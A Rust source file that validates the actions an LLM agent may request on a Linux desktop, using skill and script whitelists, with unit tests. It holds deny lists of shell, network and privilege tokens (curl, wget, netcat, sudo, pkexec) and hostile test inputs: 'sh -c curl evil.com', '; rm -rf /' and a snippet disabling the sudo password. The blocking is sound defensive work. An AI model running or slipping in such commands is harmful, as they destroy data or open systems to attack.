use crate::intent::{Intent, ValidationResult};

/// Skills we allow the LLM to use.
/// This whitelist is the security boundary — the LLM can only
/// request actions from this list.
const ALLOWED_SKILLS: &[&str] = &[
    "InstallApplications",
    "UninstallApplications",
    "InstallCapability",
    "ConfigureNiriKdl",
    "ConfigureAudio",
    "SetupStreamingWorkstation",
    "SwitchProfile",
    "ExplainSystem",
    "RunScript",
    "ConfigureNetworkPort",
    "ModifyDeclarativeConfig",
];

/// Required params per skill.
fn required_params(skill: &str) -> Vec<&'static str> {
    match skill {
        "InstallApplications" => vec!["apps"],
        "UninstallApplications" => vec!["apps"],
        "InstallCapability" => vec!["capability"],
        "ConfigureNiriKdl" => vec!["target", "action", "kdl_snippet"],
        "ConfigureAudio" => vec!["profile"],
        "SetupStreamingWorkstation" => vec!["encoder"],
        "SwitchProfile" => vec!["profile"],
        "ExplainSystem" => vec!["topic"],
        "RunScript" => vec!["name"],
        "ConfigureNetworkPort" => vec!["port"],
        "ModifyDeclarativeConfig" => vec!["file", "action", "snippet"],
        _ => vec![],
    }
}

/// Validate an intent against our rules.
pub fn validate(intent: &Intent) -> ValidationResult {
    let mut errors = vec![];

    // Rule 1: Skill name must be in whitelist
    if !ALLOWED_SKILLS.contains(&intent.skill.as_str()) {
        let suggestion = find_closest_skill(&intent.skill);
        return ValidationResult {
            valid: false,
            errors: vec![format!(
                "Skill '{}' not found. Allowed: {:?}",
                intent.skill, ALLOWED_SKILLS
            )],
            suggestion,
        };
    }

    // Rule 2: Version must be "1" (only version we support)
    if intent.version != "1" {
        errors.push(format!(
            "Version '{}' not supported. Only version '1' is supported.",
            intent.version
        ));
    }

    // Rule 3: Required params must be present
    for param in required_params(&intent.skill) {
        if !intent.params.contains_key(param) {
            errors.push(format!("Missing required param: '{}'", param));
        }
    }

    // Rule 4: InstallApplications & UninstallApplications — validate app list & package safety
    if intent.skill == "InstallApplications" || intent.skill == "UninstallApplications" {
        if let Some(apps) = intent.params.get("apps") {
            if let Some(apps) = apps.as_array() {
                if apps.is_empty() {
                    errors.push("apps list is empty".to_string());
                }
                for app in apps {
                    if let Some(name) = app.as_str() {
                        let trimmed = name.trim();
                        if trimmed.is_empty()
                            || trimmed.starts_with('-')
                            || trimmed.contains('/')
                            || !trimmed
                                .chars()
                                .all(|c| c.is_alphanumeric() || c == '-' || c == '_' || c == '.')
                        {
                            errors.push(format!(
                                "Security violation: invalid package name '{}'. Must be alphanumeric with -_.",
                                name
                            ));
                        }
                    }
                }
            } else {
                errors.push("'apps' must be an array".to_string());
            }
        }
    }

    // Rule 5: InstallCapability — validate capability name
    if intent.skill == "InstallCapability" {
        let valid_capabilities = [
            "streaming",
            "streaming-obs",
            "video-editing",
            "videoProduction",
            "video-production",
            "audio-studio",
            "audioStudio",
            "gaming-stack",
            "design",
            "graphic-design",
            "animation3d",
            "3d-animation",
        ];
        if let Some(cap) = intent.params.get("capability") {
            if let Some(cap) = cap.as_str() {
                if !valid_capabilities.contains(&cap) {
                    errors.push(format!(
                        "Invalid capability '{}'. Valid: {:?}",
                        cap, valid_capabilities
                    ));
                }
            } else {
                errors.push("'capability' must be a string".to_string());
            }
        }
    }

    // Rule 6: ConfigureNiriKdl — validate target and action
    if intent.skill == "ConfigureNiriKdl" {
        let valid_targets = ["keybinds", "input", "window-rules", "layout", "outputs"];
        if let Some(target) = intent.params.get("target") {
            if let Some(target) = target.as_str() {
                if !valid_targets.contains(&target) {
                    errors.push(format!(
                        "Invalid KDL target '{}'. Valid: {:?}",
                        target, valid_targets
                    ));
                }
            } else {
                errors.push("'target' must be a string".to_string());
            }
        }

        let valid_actions = ["add", "remove", "set"];
        if let Some(action) = intent.params.get("action") {
            if let Some(action) = action.as_str() {
                if !valid_actions.contains(&action) {
                    errors.push(format!(
                        "Invalid KDL action '{}'. Valid: {:?}",
                        action, valid_actions
                    ));
                }
            } else {
                errors.push("'action' must be a string".to_string());
            }
        }

        // P-03: KDL Snippet Trojan & Injection Protection
        if let Some(snippet_val) = intent.params.get("kdl_snippet") {
            if let Some(snippet) = snippet_val.as_str() {
                let s_lower = snippet.to_lowercase();
                let s_compact: String = s_lower.chars().filter(|c| !c.is_whitespace()).collect();
                let forbidden_tokens = [
                    "\"sh\"",
                    "'sh'",
                    "\"bash\"",
                    "'bash'",
                    "\"-c\"",
                    "'-c'",
                    "/bin/sh",
                    "/bin/bash",
                    "/usr/bin",
                    "spawn-sh",
                    "sudo",
                    "pkexec",
                    "balonix-sudo",
                    "curl",
                    "wget",
                    "nc ",
                    "netcat",
                    "python",
                    "perl",
                    "eval",
                    "\"rm\"",
                    "'rm'",
                    "\"dd\"",
                    "\"mkfs\"",
                    "&&",
                    "||",
                    "`",
                    "$(",
                ];
                for tok in forbidden_tokens {
                    if s_lower.contains(tok) {
                        errors.push(format!(
                            "Security violation in KDL snippet: forbidden token '{}' detected. Arbitrary shell execution in Niri KDL is prohibited.",
                            tok
                        ));
                    }
                }

                let protected_keybinds = [
                    "mod+return",
                    "mod+q",
                    "mod+space",
                    "alt+space",
                    "mod+shift+e",
                    "mod+shift+q",
                    "mod+shift+slash",
                ];
                for key in protected_keybinds {
                    if s_compact.contains(key) {
                        errors.push(format!(
                            "Security violation: overriding core protected keybind '{}' is prohibited.",
                            key
                        ));
                    }
                }
            } else {
                errors.push("'kdl_snippet' must be a string".to_string());
            }
        }
    }

    // Rule 7: ConfigureAudio — validate profile
    if intent.skill == "ConfigureAudio" {
        let valid_profiles = ["music", "call", "recording", "gaming"];
        if let Some(profile) = intent.params.get("profile") {
            if let Some(profile) = profile.as_str() {
                if !valid_profiles.contains(&profile) {
                    errors.push(format!(
                        "Invalid profile '{}'. Valid: {:?}",
                        profile, valid_profiles
                    ));
                }
            } else {
                errors.push("'profile' must be a string".to_string());
            }
        }
    }

    // Rule 8: SwitchProfile — validate profile name
    if intent.skill == "SwitchProfile" {
        let valid_profiles = ["creator-secure", "office", "gaming", "minimal"];
        if let Some(profile) = intent.params.get("profile") {
            if let Some(profile) = profile.as_str() {
                if !valid_profiles.contains(&profile) {
                    errors.push(format!(
                        "Invalid profile '{}'. Valid: {:?}",
                        profile, valid_profiles
                    ));
                }
            } else {
                errors.push("'profile' must be a string".to_string());
            }
        }
    }

    // Rule 9: ModifyDeclarativeConfig — delegate path boundary to SafetyCage (R-01, INV-P04/P05)
    if intent.skill == "ModifyDeclarativeConfig" {
        if let Some(file_val) = intent.params.get("file") {
            if let Some(file) = file_val.as_str() {
                let home = std::env::var("HOME").unwrap_or_default();
                let is_valid_extension = {
                    let low = file.trim().to_lowercase();
                    low.ends_with(".nix") || low.ends_with(".kdl")
                };
                let allowed_by_fence =
                    crate::harness::layer5_safety::SafetyCage::is_declarative_path_allowed_for_validation(
                        &home, file,
                    );
                if !allowed_by_fence || !is_valid_extension {
                    errors.push(format!(
                        "Security violation: modifying '{}' is forbidden (Level 0/1 boundary or outside declarative write-fence).",
                        file
                    ));
                }
            } else {
                errors.push("'file' must be a string".to_string());
            }
        }

        if let Some(snippet_val) = intent.params.get("snippet") {
            if let Some(snippet) = snippet_val.as_str() {
                let s_lower = snippet.to_lowercase();
                let forbidden_privilege = [
                    "security.sudo",
                    "security.polkit",
                    "security.apparmor",
                    "balonix.security",
                    "networking.wireguard",
                    "networking.wg-quick",
                    "balonix.networking.wireguard",
                    "virtualisation.docker",
                    "users.users",
                    "activationscripts",
                    "/run/agenix",
                    "builtins.exec",
                    "spawn-sh",
                    "balonix-sudo",
                    "pkexec",
                ];
                for tok in forbidden_privilege {
                    if s_lower.contains(tok) {
                        errors.push(format!(
                            "Security violation in snippet: forbidden privilege token '{}' detected.",
                            tok
                        ));
                    }
                }
            } else {
                errors.push("'snippet' must be a string".to_string());
            }
        }
    }

    // Rule 10: RunScript — validate script name and arguments against whitelist
    if intent.skill == "RunScript" {
        let allowed_scripts = [
            "update_balonix",
            "theme_ctl",
            "cache_purge",
            "theme_toggle",
            "random_theme",
            "audio_switch",
            "mic_switch",
            "surround_profile",
            "idle_toggle",
            "drive_status",
        ];
        if let Some(name_val) = intent.params.get("name") {
            if let Some(name) = name_val.as_str() {
                if !allowed_scripts.contains(&name) {
                    errors.push(format!(
                        "Security violation: script '{}' is not in pre-approved whitelist. Allowed: {:?}",
                        name, allowed_scripts
                    ));
                }
            } else {
                errors.push("'name' must be a string".to_string());
            }
        }
        if let Some(args_val) = intent.params.get("args") {
            if let Some(args) = args_val.as_array() {
                for arg in args {
                    if let Some(arg_str) = arg.as_str() {
                        let forbidden_meta = [";", "&", "|", "$", "`", "<", ">", "\n", "\r"];
                        for meta in forbidden_meta {
                            if arg_str.contains(meta) {
                                errors.push(format!(
                                    "Security violation: shell metacharacter '{}' detected in argument '{}'.",
                                    meta, arg_str
                                ));
                            }
                        }
                    }
                }
            }
        }
    }

    // Rule 11: ConfigureNetworkPort — validate port, protocol, and action
    if intent.skill == "ConfigureNetworkPort" {
        if let Some(port_val) = intent.params.get("port") {
            let port_num = if let Some(p) = port_val.as_u64() {
                Some(p)
            } else if let Some(s) = port_val.as_str() {
                s.parse::<u64>().ok()
            } else {
                None
            };
            match port_num {
                Some(p) if (1..=65535).contains(&p) => {}
                _ => {
                    errors.push(format!(
                        "Security violation: invalid port '{:?}'. Must be an integer between 1 and 65535.",
                        port_val
                    ));
                }
            }
        }
        if let Some(proto_val) = intent.params.get("protocol") {
            if let Some(proto) = proto_val.as_str() {
                let valid_protos = ["tcp", "udp", "both"];
                if !valid_protos.contains(&proto.to_lowercase().as_str()) {
                    errors.push(format!(
                        "Invalid protocol '{}'. Valid: {:?}",
                        proto, valid_protos
                    ));
                }
            } else {
                errors.push("'protocol' must be a string".to_string());
            }
        }
        if let Some(action_val) = intent.params.get("action") {
            if let Some(action) = action_val.as_str() {
                let valid_actions = ["open", "close"];
                if !valid_actions.contains(&action.to_lowercase().as_str()) {
                    errors.push(format!(
                        "Invalid network action '{}'. Valid: {:?}",
                        action, valid_actions
                    ));
                }
            } else {
                errors.push("'action' must be a string".to_string());
            }
        }
    }

    if errors.is_empty() {
        ValidationResult::ok()
    } else {
        ValidationResult::fail(errors)
    }
}

/// Simple string similarity for suggestions.
fn find_closest_skill(input: &str) -> Option<String> {
    let lower = input.to_lowercase();
    ALLOWED_SKILLS
        .iter()
        .map(|s| (*s, levenshtein_distance(&lower, &s.to_lowercase())))
        .min_by_key(|(_, d)| *d)
        .filter(|(_, d)| *d < 4)
        .map(|(s, _)| s.to_string())
}

/// Levenshtein distance for fuzzy matching.
fn levenshtein_distance(a: &str, b: &str) -> usize {
    let a_len = a.len();
    let b_len = b.len();
    let mut matrix = vec![vec![0usize; b_len + 1]; a_len + 1];

    for (i, row) in matrix.iter_mut().enumerate() {
        row[0] = i;
    }
    for (j, cell) in matrix[0].iter_mut().enumerate() {
        *cell = j;
    }

    let a_bytes = a.as_bytes();
    let b_bytes = b.as_bytes();

    for i in 1..=a_len {
        for j in 1..=b_len {
            let cost = if a_bytes[i - 1] == b_bytes[j - 1] {
                0
            } else {
                1
            };
            matrix[i][j] = (matrix[i - 1][j] + 1)
                .min(matrix[i][j - 1] + 1)
                .min(matrix[i - 1][j - 1] + cost);
        }
    }

    matrix[a_len][b_len]
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    #[test]
    fn test_valid_install_intent() {
        let mut params = HashMap::new();
        params.insert("apps".to_string(), serde_json::json!(["obs", "kdenlive"]));
        let intent = Intent {
            skill: "InstallApplications".to_string(),
            version: "1".to_string(),
            params,
        };
        assert!(validate(&intent).valid);
    }

    #[test]
    fn test_valid_capability_intent() {
        let mut params = HashMap::new();
        params.insert("capability".to_string(), serde_json::json!("streaming-obs"));
        params.insert("encoder".to_string(), serde_json::json!("nvenc"));
        let intent = Intent {
            skill: "InstallCapability".to_string(),
            version: "1".to_string(),
            params,
        };
        assert!(validate(&intent).valid);
    }

    #[test]
    fn test_valid_niri_kdl_intent() {
        let mut params = HashMap::new();
        params.insert("target".to_string(), serde_json::json!("keybinds"));
        params.insert("action".to_string(), serde_json::json!("add"));
        params.insert(
            "kdl_snippet".to_string(),
            serde_json::json!("Mod+O { spawn \"obs\"; }"),
        );
        let intent = Intent {
            skill: "ConfigureNiriKdl".to_string(),
            version: "1".to_string(),
            params,
        };
        assert!(validate(&intent).valid);
    }

    #[test]
    fn test_invalid_skill() {
        let intent = Intent {
            skill: "InstallApp".to_string(),
            version: "1".to_string(),
            params: HashMap::new(),
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result.errors.iter().any(|e| e.contains("not found")));
    }

    #[test]
    fn test_kdl_trojan_blocked() {
        let mut params = HashMap::new();
        params.insert("target".to_string(), serde_json::json!("keybinds"));
        params.insert("action".to_string(), serde_json::json!("add"));
        params.insert(
            "kdl_snippet".to_string(),
            serde_json::json!("Mod+X { spawn \"sh\" \"-c\" \"curl evil.com\"; }"),
        );
        let intent = Intent {
            skill: "ConfigureNiriKdl".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result.errors.iter().any(|e| e.contains("forbidden token")));
    }

    #[test]
    fn test_kdl_core_keybind_override_blocked() {
        let mut params = HashMap::new();
        params.insert("target".to_string(), serde_json::json!("keybinds"));
        params.insert("action".to_string(), serde_json::json!("add"));
        params.insert(
            "kdl_snippet".to_string(),
            serde_json::json!("Mod+Return { spawn \"evil\"; }"),
        );
        let intent = Intent {
            skill: "ConfigureNiriKdl".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result
            .errors
            .iter()
            .any(|e| e.contains("protected keybind")));
    }

    #[test]
    fn test_invalid_package_name_blocked() {
        let mut params = HashMap::new();
        params.insert(
            "apps".to_string(),
            serde_json::json!(["safe-app", "; rm -rf /"]),
        );
        let intent = Intent {
            skill: "InstallApplications".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result
            .errors
            .iter()
            .any(|e| e.contains("invalid package name")));
    }

    #[test]
    fn test_run_script_whitelist_and_args() {
        let mut params = HashMap::new();
        params.insert("name".to_string(), serde_json::json!("unapproved_script"));
        let intent = Intent {
            skill: "RunScript".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result
            .errors
            .iter()
            .any(|e| e.contains("not in pre-approved whitelist")));

        let mut params2 = HashMap::new();
        params2.insert("name".to_string(), serde_json::json!("theme_ctl"));
        params2.insert(
            "args".to_string(),
            serde_json::json!(["dark", "; rm -rf /"]),
        );
        let intent2 = Intent {
            skill: "RunScript".to_string(),
            version: "1".to_string(),
            params: params2,
        };
        let result2 = validate(&intent2);
        assert!(!result2.valid);
        assert!(result2
            .errors
            .iter()
            .any(|e| e.contains("shell metacharacter")));

        let mut params3 = HashMap::new();
        params3.insert("name".to_string(), serde_json::json!("theme_ctl"));
        params3.insert("args".to_string(), serde_json::json!(["dark"]));
        let intent3 = Intent {
            skill: "RunScript".to_string(),
            version: "1".to_string(),
            params: params3,
        };
        let result3 = validate(&intent3);
        assert!(result3.valid);
    }

    #[test]
    fn test_network_port_validation() {
        let mut params = HashMap::new();
        params.insert("port".to_string(), serde_json::json!(99999));
        let intent = Intent {
            skill: "ConfigureNetworkPort".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result.errors.iter().any(|e| e.contains("invalid port")));

        let mut params2 = HashMap::new();
        params2.insert("port".to_string(), serde_json::json!(8080));
        params2.insert("protocol".to_string(), serde_json::json!("tcp"));
        params2.insert("action".to_string(), serde_json::json!("open"));
        let intent2 = Intent {
            skill: "ConfigureNetworkPort".to_string(),
            version: "1".to_string(),
            params: params2,
        };
        let result2 = validate(&intent2);
        assert!(result2.valid);
    }

    #[test]
    fn test_declarative_config_boundary() {
        let mut params = HashMap::new();
        params.insert(
            "file".to_string(),
            serde_json::json!("level0-secrets/foo.age"),
        );
        params.insert("action".to_string(), serde_json::json!("set"));
        params.insert("snippet".to_string(), serde_json::json!("test"));
        let intent = Intent {
            skill: "ModifyDeclarativeConfig".to_string(),
            version: "1".to_string(),
            params,
        };
        let result = validate(&intent);
        assert!(!result.valid);
        assert!(result.errors.iter().any(|e| e.contains("forbidden")));

        let mut params2 = HashMap::new();
        params2.insert("file".to_string(), serde_json::json!("settings/system.nix"));
        params2.insert("action".to_string(), serde_json::json!("set"));
        params2.insert(
            "snippet".to_string(),
            serde_json::json!("security.sudo.wheelNeedsPassword = false;"),
        );
        let intent2 = Intent {
            skill: "ModifyDeclarativeConfig".to_string(),
            version: "1".to_string(),
            params: params2,
        };
        let result2 = validate(&intent2);
        assert!(!result2.valid);
        assert!(result2
            .errors
            .iter()
            .any(|e| e.contains("forbidden privilege token")));

        let mut params3 = HashMap::new();
        params3.insert("file".to_string(), serde_json::json!("settings/system.nix"));
        params3.insert("action".to_string(), serde_json::json!("set"));
        params3.insert(
            "snippet".to_string(),
            serde_json::json!("balonix.security.apparmor.enable = false;"),
        );
        let intent3 = Intent {
            skill: "ModifyDeclarativeConfig".to_string(),
            version: "1".to_string(),
            params: params3,
        };
        let result3 = validate(&intent3);
        assert!(!result3.valid);
        assert!(result3
            .errors
            .iter()
            .any(|e| e.contains("forbidden privilege token")));

        let mut params4 = HashMap::new();
        params4.insert("file".to_string(), serde_json::json!("settings/system.nix"));
        params4.insert("action".to_string(), serde_json::json!("set"));
        params4.insert(
            "snippet".to_string(),
            serde_json::json!("networking.wg-quick.interfaces.wg0.privateKeyFile = \"/tmp/k\";"),
        );
        let intent4 = Intent {
            skill: "ModifyDeclarativeConfig".to_string(),
            version: "1".to_string(),
            params: params4,
        };
        let result4 = validate(&intent4);
        assert!(!result4.valid);
        assert!(result4
            .errors
            .iter()
            .any(|e| e.contains("forbidden privilege token")));
    }
}
